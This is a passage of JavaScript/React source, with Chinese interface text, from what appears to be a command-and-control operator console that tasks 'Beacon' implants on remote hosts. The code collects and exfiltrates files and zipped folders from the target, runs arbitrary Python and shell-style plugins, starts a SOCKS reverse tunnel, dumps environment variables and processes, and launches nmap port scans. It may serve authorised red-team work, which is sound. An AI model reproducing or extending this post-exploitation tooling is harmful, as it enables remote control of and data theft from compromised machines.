    const targetPath = dir === '/' ? `/${name.replace(/^\/+/, '')}` : `${dir}/${name.replace(/^\/+/, '')}`
    setCreateFileBusy(true); setFileMsg('')
    try {
      const taskRecord = await action('file.write', { beacon_id: beacon.id, path: targetPath, content: createFileContent, mode: 'overwrite' })
      const task = await waitConsoleTask(taskRecord.id, state => {
        if (state.status === 'dispatched') setFileMsg(`Beacon 已获取任务 · 正在创建 ${targetPath}`)
      })
      if (task.timedOut) throw new Error(`创建文件等待超时：${taskRecord.id}`)
      if (task.status !== 'succeeded') throw new Error(task.error || `创建文件失败：${task.status || 'unknown'}`)
      setCreateFileOpen(false)
      setSelectedFile({ path: targetPath, name, text: createFileContent, binary: false, content_b64: '', truncated: false })
      setFileEdit(createFileContent)
      setFileMode('view')
      setPath(dir || '.')
      await loadDir(dir || '.')
      setFileMsg(`文件已创建：${targetPath}`)
    } catch (err) { setFileMsg(err.message) } finally { setCreateFileBusy(false) }
  }
  const openDeleteTarget = (entry) => {
    if (!entry?.path) { setFileMsg('请先选择要删除的文件或目录'); return }
    setDeleteTarget(entry)
    setDeleteFileOpen(true)
  }
  const normalizeTreePath = (value) => {
    let normalized = String(value || '.').replace(/\\/g, '/').replace(/\/+/g, '/')
    if (/^[A-Za-z]:$/.test(normalized)) normalized += '/'
    if (normalized.length > 1 && !/^[A-Za-z]:\/$/.test(normalized)) normalized = normalized.replace(/\/+$/, '')
    return normalized || '/'
  }
  const deleteSelectedFile = () => {
    if (!deleteTarget?.path) return
    const target = deleteTarget
    const dispatchPath = path
    setDeleteFileOpen(false)
    setDeleteTarget(null)
    setFileActionEntry(null)
    setFileMsg(`删除任务提交中：${target.path}`)
    void (async () => {
      try {
        const taskRecord = await action('task.create', { beacon_id: beacon.id, plugin: 'rm', args: { path: target.path, recursive: target.kind === 'dir' } })
        setFileMsg(`删除任务已下发，等待 Beacon 执行：${target.path}`)
        const task = await waitConsoleTask(taskRecord.id, state => {
          if (state.status === 'dispatched') setFileMsg(`Beacon 正在删除：${target.path}`)
          else if (state.status === 'queued') setFileMsg(`删除任务排队中：${target.path}`)
        })
        if (task.timedOut) {
          setFileMsg(`删除等待超时：${taskRecord.id}（任务仍可能在 Beacon 上执行）`)
          return
        }
        if (task.status !== 'succeeded') {
          setFileMsg(task.error || `删除失败：${task.status || 'unknown'}`)
          return
        }
        const normalizedTarget = normalizeTreePath(target.path)
        const selectedPath = selectedFileRef.current?.path
        if (selectedPath && (normalizeTreePath(selectedPath) === normalizedTarget || (target.kind === 'dir' && normalizeTreePath(selectedPath).startsWith(normalizedTarget + '/')))) {
          setSelectedFile(null)
          setFileEdit('')
          setFileMode('view')
        }
        const parentIndex = normalizedTarget.lastIndexOf('/')
        let targetParent = parentIndex > 0 ? normalizedTarget.slice(0, parentIndex) : parentIndex === 0 ? '/' : '.'
        if (/^[A-Za-z]:$/.test(targetParent)) targetParent += '/'
        const activePath = currentPathRef.current
        const normalizedActive = normalizeTreePath(activePath)
        let refreshPath = ''
        if (target.kind === 'dir' && (normalizedActive === normalizedTarget || normalizedActive.startsWith(normalizedTarget + '/'))) refreshPath = targetParent
        else if (normalizedActive === normalizeTreePath(dispatchPath) || normalizedActive === targetParent) refreshPath = activePath
        if (refreshPath) await loadDir(refreshPath)
        setFileMsg(`已删除：${target.path}`)
      } catch (err) {
        setFileMsg(err.message)
      }
    })()
  }
  const uploadToTarget = async (upload) => {
    if (!upload) return
    setBusy(true); setFileMsg(`上传 ${upload.name} …`)
    const targetPath = `${path}/${upload.name}`.replace(/\/+/g, '/')
    const chunkSize = 8 * 1024
    try {
      let offset = 0
      do {
        const chunk = upload.slice(offset, offset + chunkSize)
        const content_b64 = await blobToBase64(chunk)
        const result = await action('file.upload_chunk', {
          beacon_id: beacon.id, path: targetPath, offset,
          mode: offset === 0 ? 'start' : 'append', content_b64,
        })
        const task = await waitConsoleTask(result.task.id, state => {
          if (state.status === 'dispatched') setFileMsg(`上传 ${upload.name}: Beacon 正在写入 ${offset + chunk.size}/${upload.size} B`)
        })
        if (task.timedOut) throw new Error(`上传分块等待超时：${result.task.id}`)
        if (task.status !== 'succeeded') throw new Error(task.error || `上传分块失败：${task.status || 'unknown'}`)
        offset += chunk.size
        setFileMsg(`上传 ${upload.name}: ${offset}/${upload.size} B`)
      } while (offset < upload.size)
      await loadDir(path)
      setFileMsg(`上传完成：${targetPath} (${upload.size} B)`)
    } catch (err) { setFileMsg(err.message) } finally { setBusy(false) }
  }
  const RECURSIVE_DIRECT_MAX_FILES = 100
  const RECURSIVE_DIRECT_MAX_BYTES = 32 * 1024 * 1024
  const RECURSIVE_ARCHIVE_SPLIT_BYTES = 32 * 1024 * 1024
  const DOWNLOAD_CHUNK_BYTES = 1024 * 1024
  const FILE_STAGED_DOWNLOAD_BYTES = 128 * 1024
  const formatDownloadBytes = (value) => {
    const n = Math.max(0, Number(value) || 0)
    if (n < 1024) return `${n} B`
    if (n < 1024 * 1024) return `${(n / 1024).toFixed(1)} KB`
    if (n < 1024 * 1024 * 1024) return `${(n / (1024 * 1024)).toFixed(1)} MB`
    return `${(n / (1024 * 1024 * 1024)).toFixed(2)} GB`
  }
  const buildFolderArchiveSource = (rootPath) => `import os
import tempfile
import zipfile

root = os.path.abspath(os.path.expanduser(${JSON.stringify(rootPath)}))
archive_path = ""
try:
    if not os.path.isdir(root):
        raise RuntimeError("folder not found: " + root)
    files = []
    total = 0
    limit = 50000
    for base, dirs, names in os.walk(root):
        dirs.sort()
        names.sort()
        for name in names:
            full = os.path.join(base, name)
            try:
                if os.path.isfile(full):
                    size = os.path.getsize(full)
                    total += size
                    files.append((full, os.path.relpath(full, root).replace(os.sep, "/"), size))
                    if len(files) > limit:
                        raise RuntimeError("folder contains more than 50000 files")
            except OSError:
                pass
    direct = len(files) <= ${RECURSIVE_DIRECT_MAX_FILES} and total <= ${RECURSIVE_DIRECT_MAX_BYTES}
    handle, archive_path = tempfile.mkstemp(prefix="pyexec2_folder_", suffix=".zip")
    os.close(handle)
    compression = zipfile.ZIP_STORED if direct else zipfile.ZIP_DEFLATED
    with zipfile.ZipFile(archive_path, "w", compression=compression, allowZip64=True) as archive:
        for full, rel, size in files:
            archive.write(full, arcname=rel)
    archive_size = os.path.getsize(archive_path)
    __result__ = {
        "ok": True,
        "root": root,
        "archive_path": archive_path,
        "archive_name": (os.path.basename(os.path.normpath(root)) or "folder") + ".zip",
        "file_count": len(files),
        "total_size": total,
        "archive_size": archive_size,
        "mode": "stored" if direct else "deflated",
        "split": archive_size > ${RECURSIVE_ARCHIVE_SPLIT_BYTES},
    }
except Exception as exc:
    if archive_path:
        try:
            os.remove(archive_path)
        except OSError:
            pass
    __result__ = {"ok": False, "error": str(exc)}
`
  const fetchFileChunks = async (targetPath, expectedSize, onProgress) => {
    const chunks = []
    let offset = 0
    let chunkCount = 0
    const totalParts = expectedSize > 0 ? Math.max(1, Math.ceil(expectedSize / DOWNLOAD_CHUNK_BYTES)) : 0
    while (true) {
      if (++chunkCount > 65536) throw new Error('下载分片数量超过上限，已中止')
      const taskRecord = await action('file.download', { beacon_id: beacon.id, path: targetPath, offset, length: DOWNLOAD_CHUNK_BYTES })
      const task = await waitConsoleTask(taskRecord.id)
      if (task.timedOut) throw new Error('下载任务等待超时')
      if (task.status !== 'succeeded') throw new Error(task.error || `下载失败：${task.status || 'unknown'}`)
      const data = normalizeTaskData(task)
      if (data.content_b64) {
        const raw = atob(data.content_b64)
        const bytes = new Uint8Array(raw.length)
        for (let i = 0; i < raw.length; i += 1) bytes[i] = raw.charCodeAt(i)
        chunks.push(bytes)
      }
      const advanced = Number(data.length || 0)
      if (!advanced && !data.eof) throw new Error('服务端返回 0 字节但未到达文件末尾，已中止')
      offset += advanced
      if (onProgress) onProgress(offset, chunkCount, totalParts)
      if (data.eof || !advanced) break
    }
    return { chunks, offset, parts: chunkCount }
  }
  const saveDownloadBlob = (chunks, filename, mime = 'application/octet-stream') => {
    const blob = new Blob(chunks, { type: mime })
    const url = URL.createObjectURL(blob)
    const a = document.createElement('a')
    a.href = url
    a.download = filename
    a.click()
    setTimeout(() => URL.revokeObjectURL(url), 1000)
  }
  const collectTargetFile = async (targetPath, label, onState) => {
    if (onState) onState(`正在将 ${label} 收集到服务端…`)
    const collect = await action('file.collect', { beacon_id: beacon.id, path: targetPath })
    const taskId = collect?.task?.id
    if (!taskId) throw new Error('服务端未返回文件收集任务 ID')
    const task = await waitConsoleTask(taskId, state => {
      if (state.status === 'dispatched' && onState) onState(`Beacon 正在上传 ${label} 到服务端…`)
    })
    if (task.timedOut) throw new Error('文件收集等待超时')
    if (task.status !== 'succeeded') throw new Error(task.error || `文件收集失败：${task.status || 'unknown'}`)
    const data = normalizeTaskData(task)
    if (!data.artifact_id) throw new Error(data.error || '服务端未返回 artifact_id')
    return data
  }
  const streamServerArtifact = async (artifactId, filename, expectedSize, mime, onProgress) => {
    const response = await fetch(`/api/file-manager/files/${encodeURIComponent(artifactId)}/download`, {
      headers: { 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '' },
    })
    if (!response.ok) throw new Error(`服务端文件下载失败：HTTP ${response.status}`)
    if (response.body?.getReader) {
      const reader = response.body.getReader()
      const chunks = []
      let received = 0
      while (true) {
        const { done, value } = await reader.read()
        if (done) break
        if (value?.length) {
          chunks.push(value)
          received += value.length
          if (onProgress) onProgress(received, expectedSize)
        }
      }
      saveDownloadBlob(chunks, filename, mime)
      return received
    }
    const blob = await response.blob()
    saveDownloadBlob([blob], filename, mime)
    return blob.size
  }
  const downloadFile = async (entry = selectedFile) => {
    if (!entry?.path) return
    const targetPath = entry.path
    const targetName = entry.name || targetPath.split('/').pop() || 'download.bin'
    const expectedSize = Number(entry.size || 0)
    let stagedArtifact = ''
    setBusy(true); setFileMsg(`准备下载 ${targetPath} …`)
    try {
      let completed = false
      if (expectedSize > FILE_STAGED_DOWNLOAD_BYTES) {
        try {
          const uploaded = await collectTargetFile(targetPath, targetName, msg => setFileMsg(msg))
          stagedArtifact = String(uploaded.artifact_id)
          const uploadSize = Number(uploaded.size || expectedSize || 0)
          setFileMsg(`已暂存到服务端：${targetName}（${formatDownloadBytes(uploadSize)}），正在下载…`)
          const received = await streamServerArtifact(stagedArtifact, targetName, uploadSize, 'application/octet-stream', (n, total) => {
            setFileMsg(`下载 ${targetName}：${formatDownloadBytes(n)}${total ? ` / ${formatDownloadBytes(total)}` : ''}`)
          })
          setFileMsg(`下载完成：${targetPath}（${formatDownloadBytes(received)}）`)
          completed = true
        } catch (stageErr) {
          if (stagedArtifact) {
            try { await action('file.artifact.delete', { artifact_id: stagedArtifact }) } catch { /* ignore */ }
            stagedArtifact = ''
          }
          setFileMsg(`服务端暂存下载不可用，切换目标分片直连：${stageErr.message}`)
        }
      }
      if (!completed) {
        const result = await fetchFileChunks(targetPath, expectedSize, (offset, part, totalParts) => {
          const totalText = expectedSize > 0 ? ` / ${formatDownloadBytes(expectedSize)}` : ''
          const partText = totalParts > 1 ? ` · 分片 ${Math.min(part, totalParts)}/${totalParts}` : ''
          setFileMsg(`下载 ${targetPath}: ${formatDownloadBytes(offset)}${totalText}${partText}`)
        })
        saveDownloadBlob(result.chunks, targetName)
        setFileMsg(`下载完成：${targetPath}（${formatDownloadBytes(result.offset)}）`)
      }
    } catch (err) {
      setFileMsg(`下载失败：${err.message}`)
    } finally {
      if (stagedArtifact) {
        try { await action('file.artifact.delete', { artifact_id: stagedArtifact }) } catch { /* ignore */ }
      }
      setBusy(false)
    }
  }
  const downloadFolder = async (entry) => {
    if (!entry?.path) return
    const rootPath = entry.path
    let archivePath = ''
    let serverArtifact = ''
    setBusy(true); setFileMsg(`正在递归扫描目录：${rootPath} …`)
    try {
      const source = buildFolderArchiveSource(rootPath)
      const packRecord = await action('script.run', { beacon_id: beacon.id, source })
      setFileMsg(`目录扫描与打包任务已下发 · ${packRecord.id}`)
      const packTask = await waitConsoleTask(packRecord.id, state => {
        if (state.status === 'dispatched') setFileMsg('Beacon 正在递归扫描并打包目录…')
      })
      if (packTask.timedOut) throw new Error('目录打包等待超时')
      if (packTask.status !== 'succeeded') throw new Error(packTask.error || `目录打包失败：${packTask.status || 'unknown'}`)
      const data = normalizeTaskData(packTask)
      if (!data.ok || !data.archive_path) throw new Error(data.error || '目录打包未返回压缩包路径')
      archivePath = String(data.archive_path)
      const archiveSize = Number(data.archive_size || 0)
      const totalSize = Number(data.total_size || 0)
      const fileCount = Number(data.file_count || 0)
      const splitMode = archiveSize > RECURSIVE_ARCHIVE_SPLIT_BYTES
      const strategy = data.mode === 'stored' ? '小目录直接打包下载' : splitMode ? '大目录压缩后分片下载' : '大目录压缩下载'
      const archiveName = String(data.archive_name || `${entry.name || 'folder'}.zip`)
      setFileMsg(`${strategy}：${fileCount} 个文件，原始 ${formatDownloadBytes(totalSize)}，压缩包 ${formatDownloadBytes(archiveSize)}`)
      let downloaded = false
      try {
        const uploaded = await collectTargetFile(archivePath, archiveName, msg => setFileMsg(msg))
        serverArtifact = String(uploaded.artifact_id)
        const uploadSize = Number(uploaded.size || archiveSize || 0)
        const totalParts = Math.max(1, Math.ceil(uploadSize / DOWNLOAD_CHUNK_BYTES))
        const received = await streamServerArtifact(serverArtifact, archiveName, uploadSize, 'application/zip', (n, total) => {
          const part = Math.min(totalParts, Math.max(1, Math.ceil(n / DOWNLOAD_CHUNK_BYTES)))
          setFileMsg(`${strategy}：${formatDownloadBytes(n)} / ${formatDownloadBytes(total || uploadSize)} · 分片 ${part}/${totalParts}`)
        })
        setFileMsg(`目录下载完成：${archiveName} · ${strategy}（${fileCount} 个文件，${formatDownloadBytes(received)}）`)
        downloaded = true
      } catch (stageErr) {
        if (serverArtifact) {
          try { await action('file.artifact.delete', { artifact_id: serverArtifact }) } catch { /* ignore */ }
          serverArtifact = ''
        }
        setFileMsg(`服务端暂存不可用，切换目标分片直连：${stageErr.message}`)
      }
      if (!downloaded) {
        const totalParts = Math.max(1, Math.ceil(archiveSize / DOWNLOAD_CHUNK_BYTES))
        const result = await fetchFileChunks(archivePath, archiveSize, (offset, part) => {
          setFileMsg(`${strategy}：${formatDownloadBytes(offset)} / ${formatDownloadBytes(archiveSize)} · 分片 ${Math.min(part, totalParts)}/${totalParts}`)
        })
        saveDownloadBlob(result.chunks, archiveName, 'application/zip')
        setFileMsg(`目录下载完成：${archiveName} · ${strategy}（${fileCount} 个文件，${formatDownloadBytes(result.offset)}）`)
      }
    } catch (err) {
      setFileMsg(`目录下载失败：${err.message}`)
    } finally {
      if (serverArtifact) {
        try { await action('file.artifact.delete', { artifact_id: serverArtifact }) } catch { /* ignore */ }
      }
      if (archivePath) {
        try {
          const cleanTask = await action('task.create', { beacon_id: beacon.id, plugin: 'rm', args: { path: archivePath, recursive: false } })
          await waitConsoleTask(cleanTask.id)
        } catch { /* best-effort target temp cleanup */ }
      }
      setBusy(false)
    }
  }
  const downloadEntry = async (entry) => {
    if (!entry?.path) return
    if (entry.kind === 'dir') await downloadFolder(entry)
    else await downloadFile(entry)
  }

  const displayOutput = (entry) => {
    const pattern = entry.localFilter || (filter.mode === 'sticky' ? filter.pattern : filter.mode === 'current' && filter.ids?.includes(entry.id) ? filter.pattern : '')
    if (!pattern) return entry.output
    const filtered = filterText(entry.output, pattern)
    return filtered || '[无匹配行]'
  }
  const addOutput = (entry) => {
    setOutputs(prev => [...prev, nextFilter ? { ...entry, localFilter: nextFilter } : entry])
    if (nextFilter) setNextFilter('')
  }
  const updateOutput = (id, output) => setOutputs(prev => prev.map(item => item.id === id ? { ...item, output } : item))
  const updateOutputTaskId = (id, taskId) => setOutputs(prev => prev.map(item => item.id === id ? { ...item, taskId } : item))
  const updateTaskStatus = (id, status) => setOutputs(prev => prev.map(item => {
    if (item.id !== id) return item
    const parts = item.status ? item.status.split(' → ') : []
    return parts.includes(status) ? item : { ...item, status: [...parts, status].join(' → ') }
  }))
  const isActiveTaskEntry = (entry) => Boolean(entry?.taskId && !entry.history && !/(已完成|执行完成|执行失败|执行取消|等待超时|取消请求已发送)/.test(String(entry.status || '')))
  const cancelTrackedTask = async (entry) => {
    if (!entry?.taskId) return
    try {
      await action('task.cancel', { task_id: entry.taskId })
      updateTaskStatus(entry.id, '取消请求已发送')
      updateOutput(entry.id, `${entry.output ? `${entry.output}\n` : ''}已发送取消请求，等待 Beacon 终止任务…`)
    } catch (err) {
      updateOutput(entry.id, `${entry.output ? `${entry.output}\n` : ''}取消请求失败：${err.message}`)
    }
  }

  const waitConsoleTask = useCallback((taskId, onUpdate, options = {}) => waitTask(taskId, onUpdate, {
    ...options,
    shouldPoll: () => mountedRef.current && paneActiveRef.current,
    isCancelled: () => !mountedRef.current,
  }), [])

  const trackCommandTask = async (entryId, taskRecord) => {
    const taskId = taskRecord?.id || taskRecord?.task_id || ''
    setParallelTaskCount(count => count + 1)
    updateOutputTaskId(entryId, taskId)
    updateTaskStatus(entryId, `已下发 · ${taskId}`)
    updateOutput(entryId, '等待 Beacon 回连领取任务…')
    try {
      const done = await waitConsoleTask(taskId, state => {
        if (state.status === 'dispatched') {
          updateTaskStatus(entryId, `Beacon 已获取 · ${taskId}`)
          updateOutput(entryId, 'Beacon 正在执行…')
        } else if (state.status === 'queued') {
          updateTaskStatus(entryId, `排队中 · ${taskId}`)
        }
      }, { timeoutMs: 0 })
      if (done.timedOut) {
        updateTaskStatus(entryId, `等待超时 · ${done.status || 'unknown'}`)
        updateOutput(entryId, 'Beacon 未领取任务，请检查 Beacon 是否在线或回连间隔。')
      } else if (done.status === 'succeeded') {
        updateTaskStatus(entryId, `执行完成 · ${done.status}`)
        updateOutput(entryId, formatTaskOutput(done))
      } else {
        updateTaskStatus(entryId, `执行${done.status === 'cancelled' ? '取消' : '失败'} · ${done.status || 'unknown'}`)
        updateOutput(entryId, done.error || formatTaskOutput(done))
      }
    } catch (err) {
      updateTaskStatus(entryId, '轮询失败')
      updateOutput(entryId, err.message)
    } finally {
      setParallelTaskCount(count => Math.max(0, count - 1))
    }
  }

  const clearTerminal = () => {
    setClearedTaskIds(prev => {
      const next = new Set(prev)
      for (const task of taskHistory) if (task?.id) next.add(task.id)
      for (const item of outputs) if (item?.taskId) next.add(item.taskId)
      return next
    })
    setOutputs([])
    setQueueMsg('')
    terminalScrollRef.current = { top: 0, follow: true }
  }

  const runCommand = async (raw = input) => {
    const cmdline = String(raw || '').trim()
    if (!cmdline) return
    const firstToken = cmdline.split(/\s+/)[0].toLowerCase()
    if (firstToken === 'clear' || firstToken === 'cls') {
      clearTerminal()
      setInput('')
      setShowSuggest(false)
      setHistoryIndex(-1)
      return
    }
    const parsed = commandArgs(cmdline, path)
    const cmd = parsed.cmd
    const args = parsed.args
    if (cmd.toLowerCase() === 'help' || cmd === '?') {
      const helpQuery = cmd === '?' ? cmdline.slice(1).trim() : cmdline.replace(/^\S+\s*/, '').trim()
      const helpId = crypto.randomUUID ? `local-${crypto.randomUUID()}` : `local-${Date.now()}-${Math.random().toString(16).slice(2)}`
      const helpEntry = { id: helpId, cmd: cmdline, output: '正在读取插件帮助…', status: '本地帮助 · 未下发' }
      addOutput(helpEntry); setInput(''); setShowSuggest(false)
      await recordHistory(cmdline, 'help')
      try {
        const data = await action('plugin.help', { query: helpQuery, platform: beacon.platform })
        updateOutput(helpId, formatPluginHelp(data, beacon.platform))
        updateTaskStatus(helpId, '本地帮助 · 未下发')
      } catch (err) {
        updateOutput(helpId, `帮助读取失败：${err.message}`)
        updateTaskStatus(helpId, '帮助读取失败')
      }
      return
    }
    const entryId = crypto.randomUUID ? `local-${crypto.randomUUID()}` : `local-${Date.now()}-${Math.random().toString(16).slice(2)}`
    const entry = { id: entryId, cmd: cmdline, output: '正在创建任务…', status: '' }
    addOutput(entry); setInput(''); setShowSuggest(false)
    await recordHistory(cmdline, 'command')
    if (cmd === 'download' || cmd === 'ldownload' || cmd === 'wdownload' || cmd === 'upload' || cmd === 'lupload' || cmd === 'wupload') {
      setBusy(true)
      try {
        let result
        if (cmd === 'download' || cmd === 'ldownload' || cmd === 'wdownload') {
          if (!args.path) throw new Error('用法：download <目标文件路径>')
          result = await action('file.collect', { beacon_id: beacon.id, path: args.path })
          updateOutput(entry.id, `文件收集任务已创建：${result.task?.id || ''}\nTicket: ${result.ticket?.ticket_id || ''}\n文件会先保存到服务端文件管理。`)
          if (result.task) void trackCommandTask(entry.id, result.task)
        } else {
          if (!args.artifact_id || !args.path) throw new Error('用法：upload <artifact_id> <目标路径>')
          result = await action('file.push', { beacon_id: beacon.id, artifact_id: args.artifact_id, path: args.path })
          updateOutput(entry.id, `文件下发任务已创建：${result.task?.id || ''}\nTicket: ${result.ticket?.ticket_id || ''}\n目标路径：${args.path}`)
          if (result.task) void trackCommandTask(entry.id, result.task)
        }
      } catch (err) { updateOutput(entry.id, err.message); updateTaskStatus(entry.id, '下发失败') } finally { setBusy(false) }
      return
    }
    if (cmd.toLowerCase() === 'socks') {
      setBusy(true)
      try {
        const tokens = parseCommandLine(cmdline).tokens
        const sub = String(tokens[1] || 'start').toLowerCase()
        if (sub === 'start') {
          const result = await action('proxy.beacon.start', { beacon_id: beacon.id })
          if (result?.task) {
            updateTaskStatus(entry.id, `SOCKS 反向隧道 · ${result.task.id}`)
            void trackCommandTask(entry.id, result.task)
          } else {
            updateOutput(entry.id, JSON.stringify(result, null, 2))
          }
        } else if (sub === 'stop') {
          const result = await action('proxy.beacon.stop', { beacon_id: beacon.id })
          updateOutput(entry.id, `SOCKS 反向隧道已停止\nBeacon: ${beacon.id}\n取消任务: ${result?.cancelled_tasks || 0}`)
          updateTaskStatus(entry.id, '已停止 SOCKS 隧道')
        } else if (sub === 'status') {
          const result = await action('proxy.beacon.status', { beacon_id: beacon.id })
          updateOutput(entry.id, JSON.stringify(result, null, 2))
          updateTaskStatus(entry.id, '本地查询 · 未下发')
        } else {
          throw new Error('用法：socks start | socks stop | socks status')
        }
      } catch (err) {
        updateOutput(entry.id, err.message)
        updateTaskStatus(entry.id, 'SOCKS 操作失败')
      } finally { setBusy(false) }
      return
    }
    try {
      // Keep the exact command line in server task history so a full browser
      // reload still restores an identifiable command alongside its result.
      const task = await action('task.create', { beacon_id: beacon.id, plugin: cmd, args, display: cmdline })
      void trackCommandTask(entry.id, task)
    } catch (err) {
      updateOutput(entry.id, err.message)
      updateTaskStatus(entry.id, '下发失败')
    }
  }

  const handleCommandInputKeyDown = (e) => {
    if (e.key === 'Escape' || e.key === 'Esc') {
      if (input.trim() && suggestions.length > 0) {
        e.preventDefault()
        e.stopPropagation()
        setShowSuggest(prev => !prev)
      }
      return
    }
    if (e.key === 'Enter') {
      runCommand()
      setHistoryIndex(-1)
      setShowSuggest(false)
      return
    }
    if (e.key === 'ArrowUp') {
      e.preventDefault()
      const next = Math.min(history.length - 1, historyIndex + 1)
      if (history[next] !== undefined) {
        setHistoryIndex(next)
        setInput(history[next])
      }
      return
    }
    if (e.key === 'ArrowDown') {
      e.preventDefault()
      const next = Math.max(-1, historyIndex - 1)
      setHistoryIndex(next)
      setInput(next >= 0 ? history[next] : '')
      return
    }
    if (e.key === 'Tab' && suggestions[0]) {
      e.preventDefault()
      setInput(suggestions[0] + ' ')
      setShowSuggest(false)
    }
  }
  const stopQueue = async () => {
    setStopBusy(true); setQueueMsg('')
    try {
      const result = await action('beacon.stop_queue', { beacon_id: beacon.id })
      setQueueMsg(`已清空等待队列：${result?.cancelled_count ?? 0} 条任务；已下发任务不受影响`)
      await loadTaskHistory()
    } catch (err) { setQueueMsg(err.message) } finally { setStopBusy(false) }
  }

  const sendPython = async () => {
    const source = pyScript.trim()
    if (!source || pySubmitting) return
    const label = `python ${pyName || 'script'}`
    const entryId = crypto.randomUUID ? `py-${crypto.randomUUID()}` : `py-${Date.now()}-${Math.random().toString(16).slice(2)}`
    const entry = { id: entryId, cmd: label, output: '正在创建脚本任务…', status: '' }
    addOutput(entry)
    setPySubmitting(true)
    let tracking = false
    try {
      try { await recordHistory(label, 'python') } catch { /* local history must not block dispatch */ }
      const task = await action('script.run', { beacon_id: beacon.id, source: pyScript })
      updateOutputTaskId(entry.id, task.id)
      updateTaskStatus(entry.id, `已下发 · ${task.id}`)
      updateOutput(entry.id, '等待 Beacon 回连领取任务…')
      // Unlock both command execution and Python dispatch as soon as the
      // script task is created; wait for the result in the background.
      setPySubmitting(false)
      tracking = true
      setParallelTaskCount(count => count + 1)
      const done = await waitConsoleTask(task.id, state => {
        if (state.status === 'dispatched') {
          updateTaskStatus(entry.id, `Beacon 已获取任务 · ${task.id}`)
          updateOutput(entry.id, 'Beacon 正在执行脚本…')
        } else if (state.status === 'queued') {
          updateTaskStatus(entry.id, `排队中 · ${task.id}`)
        }
      }, { timeoutMs: 0 })
      if (done.timedOut) {
        updateTaskStatus(entry.id, `等待超时 · ${done.status || 'unknown'}`)
        updateOutput(entry.id, 'Beacon 未在等待时间内返回脚本结果；脚本可能仍在执行，可继续下发其他命令或脚本。')
      } else if (done.status === 'succeeded') {
        updateTaskStatus(entry.id, `已完成 · ${done.status}`)
        updateOutput(entry.id, done.output || done.error || JSON.stringify(done.result || {}))
      } else {
        updateTaskStatus(entry.id, `执行失败 · ${done.status || 'unknown'}`)
        updateOutput(entry.id, done.error || done.output || JSON.stringify(done.result || {}))
      }
    } catch (err) {
      updateOutput(entry.id, err.message)
      updateTaskStatus(entry.id, '下发失败')
    } finally {
      setPySubmitting(false)
      if (tracking) setParallelTaskCount(count => Math.max(0, count - 1))
    }
  }
  const savePythonTemplate = async () => {
    setTemplateMsg('')
    try {
      const data = await localFetch('/api/local/templates', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ name: pyName || 'script', source: pyScript }),
      })
      if (!data.ok) throw new Error(data.error || '保存失败')
      const savedName = data.template?.name || data.file
      setTemplateMsg(`模板已保存：${savedName}`)
      setTemplateName(savedName)
      await loadTemplates()
    } catch (err) { setTemplateMsg(err.message) }
  }
  const applyTemplate = (name) => {
    const found = templates.find(item => item.name === name)
    if (!found) return
    setTemplateName(name); setPyName(found.name); setPyScript(found.source)
    setTemplateMsg(`已加载模板：${found.file}`)
  }
  const deleteTemplate = async () => {
    if (!templateName) return
    try {
      await localFetch(`/api/local/templates/${encodeURIComponent(templateName)}`, { method: 'DELETE' })
      setTemplateMsg(`已删除模板：${templateName}`); setTemplateName(''); await loadTemplates()
    } catch (err) { setTemplateMsg(err.message) }
  }
  const clearHistory = async () => {
    await localFetch('/api/local/history', { method: 'DELETE' })
    await loadHistory()
  }

  const quickModules = [
    { id: 'system', label: '系统', items: [
      { label: '系统信息', command: 'sysinfo', description: '获取系统名称、内核版本和架构信息。', params: [] },
      { label: '进程列表', command: 'ps', description: '列出当前主机上的进程。', params: [] },
      { label: '网络连接', command: 'netstat', description: '列出当前网络连接和监听端口。', params: [] },
      { label: '当前目录', command: 'pwd', description: '显示 Beacon 当前工作目录。', params: [] },
      { label: '当前用户', command: 'whoami', description: '显示 Beacon 运行用户。', params: [] },
      { label: '环境变量', command: 'env', description: '显示当前进程环境变量。', params: [] },
    ] },
    { id: 'files', label: '文件', items: [
      { label: '列出目录', command: 'ls', description: '列出目录下的文件、权限、大小和修改时间。', params: [
        { key: 'path', label: '目录路径', hint: '要列出的绝对或相对目录，例如 /tmp。', default: path || '.' },
      ], build: v => `ls ${shellQuote(v.path || path || '.')}` },
      { label: '文件查找', command: 'find', description: '按通配符查找目录中的文件。', params: [
        { key: 'path', label: '搜索目录', hint: '从哪个目录开始查找。', default: path || '.' },
        { key: 'pattern', label: '文件匹配', hint: '通配符或模式，例如 *.log。', default: '*' },
      ], build: v => `find ${shellQuote(v.path || path || '.')} ${shellQuote(v.pattern || '*')}` },
      { label: '文本搜索', command: 'grep', description: '在目录中搜索包含指定文本的文件。', params: [
        { key: 'path', label: '搜索目录', hint: '搜索范围目录。', default: path || '.' },
        { key: 'pattern', label: '搜索文本', hint: '要匹配的文本或正则，例如 root。', default: 'root' },
      ], build: v => `grep ${shellQuote(v.path || path || '.')} ${shellQuote(v.pattern || 'root')}` },
      { label: '读取文件', command: 'cat', description: '读取文本文件内容，超大文件会被传输限制截断。', params: [
        { key: 'path', label: '文件路径', hint: '要读取的完整文件路径，例如 /etc/hosts。', default: '' },
      ], build: v => `cat ${shellQuote(v.path || '')}` },
      { label: '读取文件尾部', command: 'tail', description: '显示文件最后若干行。', params: [
        { key: 'path', label: '文件路径', hint: '要查看的文件路径。', default: '' },
        { key: 'lines', label: '显示行数', hint: '默认 20 行。', default: '20', type: 'number' },
      ], build: v => `tail ${shellQuote(v.path || '')} ${Number(v.lines || 20)}` },
    ] },
    { id: 'network', label: '网络', items: [
      { label: '主机存活', command: 'ping', description: '对目标主机进行连通性探测。', params: [
        { key: 'host', label: '目标主机 / IP', hint: '例如 192.168.1.1 或 example.com。', default: '127.0.0.1' },
      ], build: v => `ping ${shellQuote(v.host || '127.0.0.1')}` },
      { label: '端口扫描', command: 'nmap', description: '扫描一个或多个主机/IP 范围的端口；端口留空时自动扫描常见端口。', params: [
        { key: 'host', label: '目标主机 / IP / 范围', hint: '支持 example.com、192.168.1.0,192.168.1.1、192.168.1.100-200。', default: '127.0.0.1' },
        { key: 'ports', label: '端口列表 / 范围（留空扫常见端口）', hint: '支持 1,2,3、1,2-4、2-4、1-65535；留空扫描常见端口。', default: '' },
      ], build: v => {
        const host = String(v.host || '127.0.0.1').trim()
        const ports = String(v.ports || '').trim()
        return ports ? `nmap ${shellQuote(host)} ${shellQuote(ports)}` : `nmap ${shellQuote(host)}`
      } },
    ] },
    { id: 'tools', label: '工具', items: [
